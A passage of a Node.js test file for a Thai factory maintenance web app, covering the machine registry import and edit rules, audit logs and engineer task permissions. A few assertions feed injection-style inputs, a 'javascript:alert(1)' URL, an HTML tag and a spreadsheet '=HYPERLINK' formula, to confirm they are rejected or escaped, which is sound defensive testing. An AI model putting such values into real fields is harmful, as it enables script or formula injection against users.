      assert.strictEqual(pay.machines.find((x) => x.name === "UV 1").responsible, "วิชัย", "ทะเบียนฝั่งแอดมินส่ง responsible");
      assert.ok(Array.isArray(pay.people) && pay.people.indexOf("วิชัย") >= 0 && pay.people.indexOf("สมชาย ใจดี") >= 0, "รายชื่อแนะนำมีชื่อที่เคยกรอก");
      assert.ok(pay.people.indexOf("ช่างอทิป") >= 0 && pay.people.indexOf("Prasert") >= 0 && pay.people.every((x) => x.indexOf(",") < 0), "รายชื่อแนะนำแยกทีละคน ไม่ใช่ทั้งก้อน \"A, B\"");
      // ลิงก์ฟอร์มเปลี่ยนสูตร (ใช้ทำ QR): คอลัมน์ใหม่ · ต้องเป็น https · ไม่หลุดไป machines_()
      const iF = m.data[0].indexOf("ลิงก์ฟอร์มเปลี่ยนสูตร");
      assert.ok(iF > -1, "ชีตทะเบียนต้องถูกเติมหัวคอลัมน์ ลิงก์ฟอร์มเปลี่ยนสูตร เอง");
      m.g.apiAdminSaveMachine("admin", A({ code: "SM-B2-XP-10", name: "XPE 10", formulaUrl: " https://forms.gle/abcDEF123 " }));
      assert.strictEqual(m.data[m.data.length - 1][iF], "https://forms.gle/abcDEF123", "ตัดช่องว่างหัวท้าย");
      assert.throws(() => m.g.apiAdminSaveMachine("admin", A({ code: "SM-Z-04", name: "Zed4", formulaUrl: "javascript:alert(1)" })), /ลิงก์ฟอร์มเปลี่ยนสูตร ต้องขึ้นต้นด้วย https/);
      assert.throws(() => m.g.apiAdminSaveMachine("admin", A({ code: "SM-Z-05", name: "Zed5", formulaUrl: "http://forms.gle/x" })), /https/, "http ธรรมดาไม่รับ");
      const nB = m.audits.length;
      m.g.apiAdminSaveMachine("admin", E({ formulaUrl: "https://forms.gle/mix2" }));
      assert.strictEqual(m.data.find((x) => x[1] === "UV 1")[iF], "https://forms.gle/mix2");
      assert.ok(m.audits[nB].d.some((d) => /ลิงก์ฟอร์มเปลี่ยนสูตร/.test(d.field) && d.newValue === "https://forms.gle/mix2"), "แก้ลิงก์ลง Audit");
      assert.strictEqual(J(m.g.apiAdminSaveMachine("admin", E({ formulaUrl: "https://forms.gle/mix2" }))).saved, 0, "ค่าเดิม = ไม่เขียน");
      assert.ok(J(m.g.apiAdminGetMachines("admin")).machines.find((x) => x.name === "UV 1").formulaUrl === "https://forms.gle/mix2", "ทะเบียนฝั่งแอดมินส่ง formulaUrl");
      m.g.readSheet_ = () => m.data.slice(1).map((r) => { const o = {}; m.data[0].forEach((h, i) => { o[h] = r[i]; }); return o; });
      m.g.machinesCache_ = null; m.g.machineLinksCache_ = null;
      assert.ok(m.g.machines_().every((x) => !("formulaUrl" in x)), "machines_() (ผู้แจ้งซ่อมไม่ล็อกอิน) ไม่มีลิงก์ฟอร์มเปลี่ยนสูตร");
      // นำเข้า: คอลัมน์ที่ 12
      const ri2 = J(m.g.apiAdminImportMachines("admin", [["", "Imp R", "", "", "", "", "", "", "", "", "", "ประเสริฐ, สุชาติ"]], { defaultGroup: "เครื่องจักรรอง", commit: true }));
      assert.ok(ri2.committed, JSON.stringify(ri2.results));
      assert.strictEqual(m.data[m.data.length - 1][iResp], "ประเสริฐ, สุชาติ", "นำเข้าคอลัมน์ที่ 12 = ผู้รับผิดชอบเครื่อง (หลายคนได้)");
      const ri4 = J(m.g.apiAdminImportMachines("admin", [["", "Imp F", "", "", "", "", "", "", "", "", "", "", "https://forms.gle/imp"], ["", "Imp F2", "", "", "", "", "", "", "", "", "", "", "ftp://x"]], { defaultGroup: "เครื่องจักรรอง", commit: false }));
      assert.deepStrictEqual(ri4.results.map((x) => x.ok), [true, false], "นำเข้าคอลัมน์ที่ 13 = ลิงก์ฟอร์มเปลี่ยนสูตร (ต้อง https)");
      const ri3 = J(m.g.apiAdminImportMachines("admin", [["", "Imp R2", "", "", "", "", "", "", "", "", "", "x", "y", "z"]], { defaultGroup: "เครื่องจักรรอง", commit: false }));
      assert.match(ri3.results[0].msg, /ไม่เกิน 13/, "14 คอลัมน์ต้องถูกปฏิเสธ");
    }

    // ชิปผู้รับผิดชอบในฟอร์ม (ฝั่งหน้าเว็บ): ตัดมาจาก app.html จริง รันกับ DOM จำลอง
    {
      const html = require("fs").readFileSync(require("path").join(__dirname, "gas", "app.html"), "utf8");
      const src = html.slice(html.indexOf("const respList = "), html.indexOf("function admMachForm()"));
      const vmx = require("vm"), toasts = [], dom = { "#admMRespIn": { value: "" }, "#admMRespChips": { innerHTML: "" } };
      const ctx = vmx.createContext({ ADM: { resp: [] }, $: (q) => dom[q], toast: (m) => toasts.push(m), esc: (x) => String(x).replace(/[&<>"]/g, (c) => "&#" + c.charCodeAt(0) + ";") });
      vmx.runInContext(src, ctx);
      const run = (c) => vmx.runInContext(c, ctx);
      assert.strictEqual(run('respList("A, B;C\\n a ,, ").join("|")'), "A|B|C|a", "ชื่อต่างตัวพิมพ์ในรอบเดียวกันยังเก็บทั้งคู่ (ยุบซ้ำเฉพาะตอนเพิ่มเข้าชิป)");
      run('ADM.resp = respList("ช่างอทิป, วิชัย")');
      dom["#admMRespIn"].value = "สมศักดิ์ , ช่างอทิป";
      run('admRespAdd($("#admMRespIn").value)');
      assert.strictEqual(run('ADM.resp.join("|")'), "ช่างอทิป|วิชัย|สมศักดิ์", "เพิ่มหลายชื่อในครั้งเดียว · ชื่อที่มีแล้วไม่เพิ่มซ้ำ");
      assert.strictEqual(dom["#admMRespIn"].value, "", "เพิ่มแล้วล้างช่องพิมพ์");
      assert.strictEqual((dom["#admMRespChips"].innerHTML.match(/data-respx="/g) || []).length, 3, "วาดชิปครบ 3 ใบ แต่ละใบมีปุ่ม ×");
      run('admRespAdd("ช่างอทิป".toUpperCase()); admRespAdd("   ")');
      assert.strictEqual(run("ADM.resp.length"), 3, "ชื่อเดิมตัวพิมพ์ต่าง/ช่องว่างล้วน ไม่เพิ่ม");
      run("ADM.resp.splice(1, 1); admRespPaint()");
      assert.strictEqual(run('ADM.resp.join("|")'), "ช่างอทิป|สมศักดิ์", "กด × เอาออกทีละคน");
      run('admRespAdd("ก1,ก2,ก3,ก4,ก5,ก6,ก7,ก8,ก9,ก10,ก11,ก12,ก13")');
      assert.strictEqual(run("ADM.resp.length"), 12, "เกิน 12 คนถูกตัดที่ 12");
      assert.ok(toasts.some((t) => /ไม่เกิน 12/.test(t)), "เกิน 12 คนต้องแจ้งผู้ใช้");
      run('ADM.resp = ["<b>x</b>"]; admRespPaint()');
      assert.ok(!/<b>x<\/b>/.test(dom["#admMRespChips"].innerHTML), "ชื่อถูก escape ในชิป (กัน HTML แทรก)");
      assert.ok(/admRespAdd\(\$\("#admMRespIn"\)\?\.value\), ADM\.resp\.join\(", "\)/.test(html), "ปุ่มบันทึกรวมชื่อที่พิมพ์ค้างอยู่ในช่องด้วย ไม่ทิ้ง");
    }

    // จัดหมวดทีเดียวหลายเครื่อง (แอดมินกำหนดเอง) — ทั้งชุดผ่านหรือไม่เขียนเลย
    const val = (name) => (m.data.find((x) => x[1] === name) || [])[iScope] || "";
    const nAud = m.audits.length;
    const bulk = J(m.g.apiAdminSetMachineScopes("admin", [{ name: "UV 1", scope: "Utility" }, { name: " air pump ", scope: "facility" }, { name: "Chiller X", scope: "Utility" }]));
    assert.deepStrictEqual([val("UV 1"), val("Air pump"), val("Chiller X")], ["Utility", "Facility", "Utility"], "ชื่อไม่สนตัวพิมพ์/ช่องว่าง ค่าถูกปรับรูปแบบ");
    assert.strictEqual(bulk.saved, 2, "Chiller X เป็น Utility อยู่แล้ว ไม่นับว่าแก้");
    assert.strictEqual(m.audits.length, nAud + 1, "ลง Audit หนึ่งรายการต่อการจัดหมวดหนึ่งครั้ง");
    assert.ok(m.audits[nAud].d.length === 2 && m.audits[nAud].d.every((d) => /ขอบเขตงาน/.test(d.field)), "Audit ต้องแยกบรรทัดต่อเครื่อง");
    assert.ok(Array.isArray(bulk.machines) && bulk.machines.find((x) => x.name === "UV 1").scope === "Utility", "ส่งทะเบียนสดกลับไปให้หน้าจอ");
    assert.strictEqual(J(m.g.apiAdminSetMachineScopes("admin", [{ name: "UV 1", scope: "Utility" }])).saved, 0, "ไม่มีอะไรเปลี่ยน = ไม่เขียน ไม่ลง Audit");
    assert.strictEqual(m.audits.length, nAud + 1);
    m.g.apiAdminSetMachineScopes("admin", [{ name: "UV 1", scope: "" }]);
    assert.strictEqual(val("UV 1"), "", "ส่งค่าว่าง = ล้างกลับเป็นเครื่องผลิต");
    const snap2 = JSON.stringify(m.data);
    assert.throws(() => m.g.apiAdminSetMachineScopes("admin", [{ name: "Air pump", scope: "Utility" }, { name: "ไม่มีเครื่องนี้", scope: "Utility" }]), /ไม่มีเครื่องนี้/, "ชื่อที่ไม่พบต้องบอกชื่อ");
    assert.throws(() => m.g.apiAdminSetMachineScopes("admin", [{ name: "Air pump", scope: "Utility" }, { name: "UV 1", scope: "Office" }]), /ขอบเขตงาน/);
    assert.strictEqual(JSON.stringify(m.data), snap2, "ผิดแถวเดียวต้องไม่เขียนสักแถว");
    assert.throws(() => m.g.apiAdminSetMachineScopes("admin", []), /ไม่มี/);
    assert.throws(() => m.g.apiAdminSetMachineScopes("admin", Array.from({ length: 501 }, () => ({ name: "UV 1", scope: "" }))), /ไม่เกิน 500/);
    ["tv", "lead"].forEach((tk) => assert.throws(() => m.g.apiAdminSetMachineScopes(tk, [{ name: "UV 1", scope: "Utility" }]), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/));
    assert.ok(/function apiAdminSetMachineScopes\(token, changes\) \{\s*var admin = requireAuth_\(token, 'ADMIN'\)/.test(code), "ต้องเป็นแอดมินเท่านั้น");
  }
  assert.strictEqual(nr[7], "XPE2, XPE-2", "ชื่อเดิมตัดช่องว่าง/ตัวซ้ำ (ไม่สนตัวพิมพ์)");
  assert.deepStrictEqual([m.audits[0].a, m.audits[0].who, m.g.cleared], ["เพิ่มเครื่องจักร", "แอดมิน", 1]);
  assert.strictEqual(r.machines.length, 5);
  // เพิ่มแบบไม่มีรหัส (เครื่องเล็ก ๆ) ได้ · รหัสว่างซ้ำกันได้
  m.g.apiAdminSaveMachine("admin", A({ code: "", name: "ปั๊มน้ำ 1", group: "อุปกรณ์สนับสนุน", aliases: "" }));
  assert.strictEqual(m.data[len0 + 1][0], "");

  // แก้: เปลี่ยนชื่อ → ชื่อเก่าเข้า alias · ผู้ดูแล/ยี่ห้อ · ไม่แตะแถวอื่น
  const others = JSON.stringify(m.data.filter((_, i) => i !== 2));
  r = J(m.g.apiAdminSaveMachine("admin", E({ orig: "UV 1", name: "UV Line 1", owner: "ช่าง UV ใหม่", detail: "Guosen" })));
  assert.deepStrictEqual([m.data[2][1], m.data[2][7], m.data[2][6], m.data[2][4]], ["UV Line 1", "UV1, UV 1", "ช่าง UV ใหม่", "Guosen"]);
  assert.strictEqual(JSON.stringify(m.data.filter((_, i) => i !== 2)), others, "แถวอื่นต้องไม่ขยับ");
  assert.strictEqual(m.audits[m.audits.length - 1].a, "แก้เครื่องจักร");
  assert.ok(m.audits[m.audits.length - 1].d.every((d) => d.field.startsWith("UV 1 · ")));
  // ตั้งชื่อกลับเป็นชื่อเดิม (ซึ่งอยู่ใน alias) → ไม่ซ้ำตัวเอง
  m.g.apiAdminSaveMachine("admin", E({ orig: "UV Line 1", name: "UV 1", aliases: "UV1, UV 1" }));
  assert.strictEqual(m.data[2][7], "UV1, UV Line 1", "ชื่อปัจจุบันไม่อยู่ใน alias ของตัวเอง ชื่อที่ถูกแทนเข้า alias");

  // "ลบ" = ปิดใช้งาน: ช่องที่เป็นกล่องติ๊กคงเป็นกล่องติ๊ก · ไม่ลบแถว · เปิดกลับได้
  const rows0 = m.data.length;
  m.g.apiAdminSaveMachine("admin", E({ aliases: "UV1, UV Line 1", active: false }));
  assert.deepStrictEqual([m.data[2][8], typeof m.data[2][8], m.data.length], [false, "boolean", rows0]);
  m.g.apiAdminSaveMachine("admin", E({ aliases: "UV1, UV Line 1", active: true }));
  assert.strictEqual(m.data[2][8], true);
  m.g.apiAdminSaveMachine("admin", E({ orig: "Extrusion 1 - 80", code: "SM-B4-EX-01", name: "Extrusion 1 - 80", owner: "ช่าง Ext", detail: "SWDB-1", provider: "Sky win", location: "อาคาร B4", aliases: "Ext1-80, Ext 1", active: false }));
  assert.strictEqual(m.data[1][8], "ไม่", "ช่องข้อความคงเป็นข้อความ ใช่/ไม่");
  // ไม่เปลี่ยน = ไม่เขียน ไม่ลง Audit ไม่ล้างแคช
  const n0 = m.audits.length, c0 = m.g.cleared;
  assert.strictEqual(J(m.g.apiAdminSaveMachine("admin", E({ aliases: "UV1, UV Line 1" }))).saved, 0);
  assert.deepStrictEqual([m.audits.length, m.g.cleared], [n0, c0]);
  // เครื่องที่ยังไม่มีรหัส: เติมรหัสได้ครั้งเดียว
  m.g.apiAdminSaveMachine("admin", E({ orig: "Air pump", code: "SM-AP-01", name: "Air pump", group: "อุปกรณ์สนับสนุน", location: "", owner: "", aliases: "" }));
  assert.strictEqual(m.data[3][0], "SM-AP-01");
  assert.throws(() => m.g.apiAdminSaveMachine("admin", E({ orig: "Air pump", code: "SM-AP-02", name: "Air pump", group: "อุปกรณ์สนับสนุน", aliases: "" })), /แก้ไม่ได้/);

  // ชื่อซ้ำอยู่แล้วในชีต → ไม่ยอมแก้ (ไม่รู้ว่าแถวไหน)
  m.data.push(["", "air PUMP", "เครื่องจักรรอง", "", "", "", "", "", "ใช่"]);
  assert.throws(() => m.g.apiAdminSaveMachine("admin", E({ orig: "Air pump", code: "SM-AP-01", name: "Air pump", group: "อุปกรณ์สนับสนุน" })), /ซ้ำในชีตทะเบียน/);
  assert.ok(J(m.g.apiAdminGetMachines("admin")).machines.filter((x) => x.name.toLowerCase() === "air pump").every((x) => x.dup));

  // ขาดคอลัมน์ → บอกให้รัน upgradeSheet
  m = mk(); m.data[0][8] = "";
  assert.throws(() => m.g.apiAdminGetMachines("admin"), /ไม่มีคอลัมน์ "ใช้งาน"/);

  // นำเข้าหลายเครื่อง: ตรวจอย่างเดียวไม่เขียน · ผิดแถวเดียวไม่นำเข้าเลย · ไม่ทับของเดิม · แถวซ้ำกันเองถูกจับ
  m = mk();
  const imp = (rows, o) => J(m.g.apiAdminImportMachines("admin", rows, Object.assign({ defaultGroup: "เครื่องจักรหลัก", commit: false }, o)));
  ["tv", "lead"].forEach((tk) => assert.throws(() => m.g.apiAdminImportMachines(tk, [["", "x"]], { commit: true }), /ไม่มีสิทธิ์|ดูข้อมูลได้อย่างเดียว/));
  assert.throws(() => imp([]), /ไม่มีแถว/);
  assert.throws(() => imp(Array.from({ length: 301 }, () => ["", "x"])), /ไม่เกิน 300/);
  const mixed = [
    ["SM-NEW-1", "เครื่อง A", "", "อาคาร B1", "", "", "ช่าง X", "A1, เอ"], ["", "เครื่อง B", "เครื่องจักรรอง"],
    ["SM-NEW-1", "ซ้ำรหัสกับแถวแรก"], ["", "uv 1"], ["", ""], ["", "เครื่อง C", "ประเภทแปลก"], ["", "เครื่อง D", "", "", "", "", "", "UV1"],
    ["a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l", "m", "n"], "ไม่ใช่แถว", ["", "เครื่อง A"]
  ];
  const nBefore = m.data.length;
  let rr = imp(mixed);
  assert.deepStrictEqual([rr.okCount, rr.errCount, rr.committed], [2, 8, false]);
  const msgs = rr.results.map((x) => x.msg);
  assert.ok(rr.results[0].ok && rr.results[1].ok);
  assert.match(msgs[2], /รหัส "SM-NEW-1" ใช้กับเครื่อง "เครื่อง A"/, "ซ้ำกับแถวก่อนหน้าในชุดเดียวกันต้องถูกจับ");
  assert.match(msgs[3], /ใช้กับเครื่อง "UV 1"/);
  assert.match(msgs[4], /ต้องใส่ชื่อ/);
  assert.match(msgs[5], /ไม่มีในทะเบียน/);
  assert.match(msgs[6], /ชื่อเดิม "UV1" ใช้กับเครื่อง "UV 1"/);
  assert.match(msgs[7], /14 คอลัมน์/);
  assert.match(msgs[8], /รูปแบบแถว/);
  assert.match(msgs[9], /ชื่อ "เครื่อง A" ใช้กับเครื่อง "เครื่อง A"/);
  assert.strictEqual(m.data.length, nBefore, "ตรวจอย่างเดียวห้ามเขียน");
  rr = imp(mixed, { commit: true });
  assert.deepStrictEqual([rr.committed, m.data.length, m.audits.length], [false, nBefore, 0], "มีแถวผิดแม้ตั้ง commit ก็ต้องไม่เขียนอะไรเลย");

  const good = [["SM-NEW-1", "เครื่อง A", "", "อาคาร B1", "", "", "ช่าง X", "A1, เอ"], ["", "เครื่อง B", "เครื่องจักรรอง"], ["", "=HYPERLINK(\"x\")"]];
  rr = imp(good, { commit: true });
  assert.deepStrictEqual([rr.committed, rr.okCount, rr.errCount, m.data.length], [true, 3, 0, nBefore + 3]);
  assert.deepStrictEqual(m.data[nBefore].slice(0, 9), ["SM-NEW-1", "เครื่อง A", "เครื่องจักรหลัก", "อาคาร B1", "", "", "ช่าง X", "A1, เอ", "ใช่"], "ช่องประเภทว่าง = ประเภทเริ่มต้น");
  assert.strictEqual(m.data[nBefore + 1][2], "เครื่องจักรรอง");
  assert.strictEqual(m.data[nBefore + 2][1][0], "'", "ชื่อที่ขึ้นต้นด้วย = ถูกกันไม่ให้เป็นสูตร");
  assert.ok(m.data.slice(nBefore).every((r) => r.length === HEAD.length + 5));
  assert.deepStrictEqual([m.audits.length, m.audits[0].a, m.audits[0].d.length, m.g.cleared], [1, "นำเข้าเครื่องจักร", 3, 1]);
  assert.strictEqual(rr.machines.length, 4 + 3, "ผลส่งกลับเป็นทะเบียนสด");
  assert.strictEqual(m.data[1][1], "Extrusion 1 - 80", "ของเดิมไม่ถูกแตะ");
  // นำเข้าซ้ำชุดเดิม = ซ้ำทุกแถว ไม่เขียน (ปลอดภัยถ้ากดสองรอบ)
  rr = imp(good, { commit: true });
  assert.deepStrictEqual([rr.committed, rr.errCount, m.data.length], [false, 2, nBefore + 3], "แถวที่ซ้ำถูกจับ (แถวสูตร: ชีตจำลองเก็บ ' ไว้ในค่า ชีตจริงอ่านกลับเป็นข้อความเดิมจึงซ้ำด้วย)");

  // ไม่มีทางลบแถวจริง
  const srv = code.slice(code.indexOf("function machinesTable_()"), code.indexOf("function notifyNewTicket_(t)"));
  assert.ok(!/deleteRow|clearContent|apiAdminDelete|removeRow/.test(srv), "ส่วนทะเบียนเครื่องจักรต้องไม่ลบแถวจริง");

  // หน้าเว็บ
  assert.ok(/data-admsub="machines"/.test(idx));
  assert.ok(/gsAuth\("apiAdminImportMachines", rows, \{ defaultGroup: I\.group, commit \}\)/.test(app) && /id="admMImpGo"/.test(app) && /id="admMImpText"/.test(app), "หน้านำเข้า: ตรวจก่อน แล้วค่อยนำเข้า");
  assert.ok(/R && !R\.errCount && R\.okCount && !I\.dirty/.test(app), "ปุ่มนำเข้าเปิดได้เฉพาะเมื่อผ่านทุกแถวและข้อความไม่ถูกแก้หลังตรวจ");
  const js = app.slice(app.indexOf("const ADM = "), app.indexOf("async function rdAccess()"));
  assert.ok(/machines: \["apiAdminGetMachines", "mach"/.test(js) && /gsAuth\("apiAdminSaveMachine", p\)/.test(js));
  assert.ok(/if \(ADM\.mach\.saved\) loadConfig\(\);/.test(js), "บันทึกแล้วรายการเครื่องในหน้าแจ้งซ่อมต้องรีเฟรช");
  assert.ok(/\(m && m\.code \? " readonly" : ""\)/.test(js) || /readonly/.test(js), "รหัสเครื่องที่ตั้งแล้วแก้ไม่ได้ในฟอร์ม");
  assert.ok(!/delete|ลบถาวร"|data-mdel/.test(js.replace(/ไม่มีปุ่มลบถาวร[^<]*/g, "").replace(/"ลบ" ออกจากรายการ[^<]*/g, "")), "ไม่มีปุ่มลบถาวร");
}

/* ═══ งานวิศวกร: เฉพาะ ENG/LEAD/ADMIN · วิศวกรแก้เฉพาะงานตัวเอง · ผู้จัดการมอบงาน/แก้ทุกงาน · ไม่ลบ · ไทม์ไลน์ลงทุกการเปลี่ยน ═══ */
{
  const code = fs.readFileSync("gas/Code.gs", "utf8"), app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  const mk = () => {
    const g = {}; vm.runInNewContext(code, g);
    const sheets = {}, audits = [];
    const mkSheet = (head) => {
      const data = [head.slice()];
      return { data, getLastRow: () => data.length,
        appendRow: (r) => { data.push(r.slice()); },
        getRange: (r, c, nr, nc) => ({
          getValues: () => data.slice(r - 1, r - 1 + (nr || 1)).map((row) => { const o = row.slice(c - 1, c - 1 + (nc || 1)); while (o.length < (nc || 1)) o.push(""); return o; }),
          setNumberFormat() { return this; },
          setValues(vs) { vs.forEach((row, i) => { data[r - 1 + i] = data[r - 1 + i] || []; row.forEach((v, j) => { data[r - 1 + i][c - 1 + j] = v; }); }); return this; }
        }) };
    };
    g.partSheet_ = (name, head) => { if (!sheets[name]) sheets[name] = mkSheet(head); };
    g.sheet_ = (name) => { if (!sheets[name]) throw new Error("ไม่พบชีต " + name); return sheets[name]; };
    g.partsRead_ = (name) => { const s = sheets[name]; if (!s || s.data.length < 2) return []; const h = s.data[0]; return s.data.slice(1).map((r) => Object.fromEntries(h.map((k, i) => [k, r[i] === undefined ? "" : r[i]]))); };
    g.SpreadsheetApp = { flush() {} };
    g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) };
    g.Logger = { log() {} };
    g.rdToday_ = () => "2026-10-21";
    g.writeAudit_ = (a, id, d, who) => audits.push({ a, id, who });
    const USERS = { eng1: { name: "วิศวกรหนึ่ง", role: "ENG", email: "e1@x" }, eng2: { name: "วิศวกรสอง", role: "ENG", email: "e2@x" },
                    lead: { name: "ผู้จัดการ", role: "LEAD", email: "l@x" }, admin: { name: "แอดมิน", role: "ADMIN", email: "a@x" },
                    tech: { name: "ช่าง", role: "TECH", email: "t@x" }, mt: { name: "ช่างซ่อม", role: "MT", email: "m@x" } };
    g.requireAuth_ = (tk) => { if (tk === "tv") throw new Error("บัญชี TV ดูข้อมูลได้อย่างเดียว"); if (!USERS[tk]) throw new Error("ต้องเข้าสู่ระบบก่อน"); return Object.assign({}, USERS[tk]); };
    g.team_ = () => [{ name: "วิศวกรหนึ่ง", role: "ENG" }, { name: "วิศวกรสอง", role: "ENG" }, { name: "ผู้จัดการ", role: "LEAD" }, { name: "แอดมิน", role: "ADMIN" }, { name: "ช่าง", role: "TECH" }];
    g.assertKnownMachine_ = (n) => { if (n !== "UV 1") throw new Error('ไม่พบเครื่องจักร "' + n + '" ในทะเบียน'); return n; };
    return { g, sheets, audits };
  };
  const J = (o) => JSON.parse(JSON.stringify(o));
  const T = (extra) => Object.assign({ name: "ปรับปรุงระบบน้ำหล่อเย็น UV 1", type: "ปรับปรุงเครื่องจักร", machine: "UV 1", owner: "วิศวกรหนึ่ง", priority: "ด่วน", status: "ยังไม่เริ่ม", start: "2026-10-20", due: "2026-11-15", pct: 0, ticket: "MT-0362/2569", note: "ลดอุณหภูมิ" }, extra);
  let m = mk();
  const API = ["apiEngBoard", "apiEngLog", "apiEngNote", "apiEngSaveTask", "apiEngSaveProject", "apiEngReportData", "apiEngReportPdf", "apiEngSetStatus", "apiEngReportPreview"];

  // สิทธิ์: ช่าง/ช่างซ่อม/TV/คนไม่ล็อกอิน เข้าไม่ได้ทุกทาง — ENG/LEAD/ADMIN เข้าได้
  ["tech", "mt", "tv", "nobody"].forEach((tk) => {
    assert.throws(() => m.g.apiEngBoard(tk), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "board " + tk);
    assert.throws(() => m.g.apiEngSaveTask(tk, T()), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "save " + tk);
    assert.throws(() => m.g.apiEngLog(tk, "ENG-26-001"), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "log " + tk);
    assert.throws(() => m.g.apiEngNote(tk, "ENG-26-001", "x"), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "note " + tk);
    assert.throws(() => m.g.apiEngSaveProject(tk, { name: "x", owner: "วิศวกรหนึ่ง" }), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "project " + tk);
    assert.throws(() => m.g.apiEngReportData(tk, { from: "2026-01-01", to: "2026-12-31" }), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "report data " + tk);
    assert.throws(() => m.g.apiEngReportPdf(tk, { from: "2026-01-01", to: "2026-12-31" }), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "report pdf " + tk);
    assert.throws(() => m.g.apiEngReportPreview(tk, { from: "2026-01-01", to: "2026-12-31" }), /วิศวกรและผู้จัดการ|TV|เข้าสู่ระบบ/, "report preview " + tk);
  });
  assert.strictEqual(Object.keys(m.sheets).length, 0, "คนไม่มีสิทธิ์ต้องไม่ทำให้เกิดชีต/ข้อมูล");
  const lv = (tk) => J(m.g.apiEngBoard(tk)).level;
  assert.deepStrictEqual([lv("eng1"), lv("lead"), lv("admin")], ["engineer", "manager", "manager"]);
  const board = J(m.g.apiEngBoard("lead"));
  assert.deepStrictEqual([board.tasks.length, board.people, board.today], [0, ["วิศวกรหนึ่ง", "วิศวกรสอง", "ผู้จัดการ", "แอดมิน"], "2026-10-21"]);
  assert.ok(!board.people.includes("ช่าง"), "ผู้รับผิดชอบเลือกได้เฉพาะวิศวกร/ผู้จัดการ");
  assert.deepStrictEqual(board.opts.priorities, ["วิกฤต", "ด่วน", "ปกติ", "ไม่เร่งด่วน"]);

  // สร้างงาน: วิศวกรสร้างให้ตัวเองเท่านั้น · ผู้จัดการมอบให้ใครก็ได้ · รหัสเรียงเลข
  const a = J(m.g.apiEngSaveTask("eng1", T()));
  assert.strictEqual(a["รหัสงาน"], "ENG-26-001");
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ owner: "วิศวกรสอง" })), /สร้างงานให้ตัวเองเท่านั้น/);
  const b = J(m.g.apiEngSaveTask("lead", T({ name: "ทำ WI เครื่อง Cut-Slot", owner: "วิศวกรสอง", machine: "", type: "เอกสาร/WI/มาตรฐาน" })));
  assert.deepStrictEqual([b["รหัสงาน"], b["ผู้รับผิดชอบ"], b["สร้างโดย"]], ["ENG-26-002", "วิศวกรสอง", "ผู้จัดการ"]);
  assert.strictEqual(m.g.apiEngBoard("eng2").tasks.length, 2, "ทุกคนที่เข้าได้เห็นงานของทุกคน");
  assert.strictEqual(m.sheets["RD-Log"], undefined, "งานวิศวกรต้องไม่เขียนลง RD-Log");
  assert.deepStrictEqual(m.audits.map((x) => x.a), ["งานวิศวกร (เพิ่ม)", "งานวิศวกร (เพิ่ม)"]);

  // ตรวจค่า
  [
    [T({ name: " " }), /ต้องระบุชื่องาน/], [T({ type: "ไม่มี" }), /ประเภท/], [T({ priority: "สุดยอด" }), /ความสำคัญ/], [T({ status: "x" }), /สถานะ/],
    [T({ start: "2026-11-20", due: "2026-11-01" }), /ไม่ก่อนวันเริ่ม/], [T({ due: "2026-02-30" }), /กำหนดเสร็จ/], [T({ pct: 101 }), /ความคืบหน้า/], [T({ pct: "abc" }), /ความคืบหน้า/],
    [T({ machine: "เครื่องผี" }), /ไม่พบเครื่องจักร/], [T({ ticket: "x".repeat(41) }), /ยาวเกิน/], [T({ note: "x".repeat(1001) }), /ยาวเกิน/],
    [T({ status: "ยกเลิก" }), /สร้างงานใหม่เป็นสถานะยกเลิกไม่ได้|เหตุผล/], [T({ id: "ENG-26-099" }), /ไม่พบงาน/]
  ].forEach(([p, re]) => assert.throws(() => m.g.apiEngSaveTask("lead", Object.assign(p, p.id ? {} : {})), re, JSON.stringify(p)));
  assert.throws(() => m.g.apiEngSaveTask("lead", T({ owner: "ช่าง" })), /ต้องเป็นวิศวกรหรือผู้จัดการ/, "มอบให้ช่างไม่ได้");
  assert.throws(() => m.g.apiEngSaveTask("lead", T({ owner: "คนที่ไม่มี" })), /ต้องเป็นวิศวกรหรือผู้จัดการ/);
  assert.strictEqual(m.sheets["ENG-งาน"].data.length, 3, "ที่ผิดต้องไม่เขียน");

  // แก้งาน: วิศวกรแก้ได้เฉพาะของตัวเอง · ย้ายเจ้าของไม่ได้ · ผู้จัดการย้ายได้
  assert.throws(() => m.g.apiEngSaveTask("eng2", Object.assign(T({ id: "ENG-26-001", owner: "วิศวกรหนึ่ง" }), {})), /แก้ได้เฉพาะงานของตัวเอง/);
  assert.throws(() => m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", owner: "วิศวกรสอง" })), /เปลี่ยนผู้รับผิดชอบได้เฉพาะผู้จัดการ/);
  let r = J(m.g.apiEngSaveTask("eng1", T({ id: "ENG-26-001", status: "กำลังทำ", pct: 30, update: "สั่งปั๊มใหม่แล้ว" })));
  assert.deepStrictEqual([r["สถานะ"], r["ความคืบหน้า"], r["สร้างโดย"]], ["กำลังทำ", 30, "วิศวกรหนึ่ง"], "แก้แล้วผู้สร้างเดิมไม่เปลี่ยน");
  let log = J(m.g.apiEngLog("lead", "ENG-26-001"));
  assert.deepStrictEqual(log.map((x) => x["ชนิด"]), ["สร้างงาน", "เปลี่ยนสถานะ", "อัปเดต"]);
  assert.ok(/สถานะ: ยังไม่เริ่ม → กำลังทำ/.test(log[1]["ข้อความ"]) && /ความคืบหน้า: 0% → 30%/.test(log[1]["ข้อความ"]));
  assert.strictEqual(log[2]["ข้อความ"], "สั่งปั๊มใหม่แล้ว");
  assert.strictEqual(log[2]["ผู้บันทึก"], "วิศวกรหนึ่ง");
  assert.ok(J(m.g.apiEngLog("lead", "ENG-26-002")).every((x) => x["รหัสงาน"] === "ENG-26-002"), "ไทม์ไลน์แยกตามงาน");
  m.g.apiEngSaveTask("lead", T({ id: "ENG-26-001", owner: "วิศวกรสอง", status: "กำลังทำ", pct: 30 }));
  log = J(m.g.apiEngLog("lead", "ENG-26-001"));
